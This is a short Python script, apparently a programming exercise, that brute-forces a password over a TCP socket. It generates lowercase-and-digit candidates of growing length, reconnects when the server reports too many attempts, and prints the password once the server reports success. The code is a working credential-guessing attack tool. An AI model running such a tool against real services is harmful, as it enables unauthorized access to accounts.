import sys
import socket
import itertools

class PasswordTester:
    def __init__(self, ip_address, port):
        self.ip_address = ip_address
        self.port = port
        # creating the socket
        self.client_socket = socket.socket()

        # Connect to a host and a port using the socket.
        self.address = (ip_address, port)
        self.client_socket.connect(self.address)

    def refresh_connection(self):
        self.client_socket.close()
        self.client_socket = socket.socket()
        self.client_socket.connect(self.address)

    def test_password(self, password_to_test):
        # converting to bytes
        # print(password_to_test)
        data = password_to_test.encode()
        # sending through socket
        self.client_socket.send(data)
        # Receive the server’s response.
        response = self.client_socket.recv(1024)
        # decoding from bytes to string
        response = response.decode()
        # print(response)
        if response == 'Too many attempts':
            self.refresh_connection()
            return self.test_password(password_to_test)
        elif response == 'Connection success!':
            return True
        else:
            return False

        '''If the password is correct, you will receive the Connection success! message 
                from the server. Otherwise, you will receive the Wrong password! message. 
                The server itself cannot receive more than a million attempts, 
                so if your program works indefinitely, you will see the unfortunate message 
                Too many attempts.'''

class PasswordGenerator:
    def __init__(self):
        self.password_symbols = 'abcdefghijklmnopqrstuvwxyz0123456789'
        self.index = 0
        self.number_of_symbols = 1
        self.my_iterator = itertools.product(self.password_symbols)

    def next(self):
        try:
            next_password = next(self.my_iterator)
            self.index += 1
            return next_password
        except StopIteration:
            self.index += 1
            self.number_of_symbols += 1
            self.my_iterator = itertools.product(self.password_symbols, repeat=self.number_of_symbols)
            return next(self.my_iterator)

def main():
    args = sys.argv  # we get the list of arguments from command line
    # print('Arguments:', args)
    parameters = {'ip_address': args[1], 'port': int(args[2])}
    # print(parameters)

    my_hacker = PasswordTester(parameters['ip_address'], parameters['port'])
    my_password_generator = PasswordGenerator()


    while True:
        # print(my_password_generator.index, ''.join(my_password_generator.next()))
        password = ''.join(my_password_generator.next())
        if my_hacker.test_password(password):
            # print('true password')
            print(password)
            break


if __name__ == '__main__':
    main()
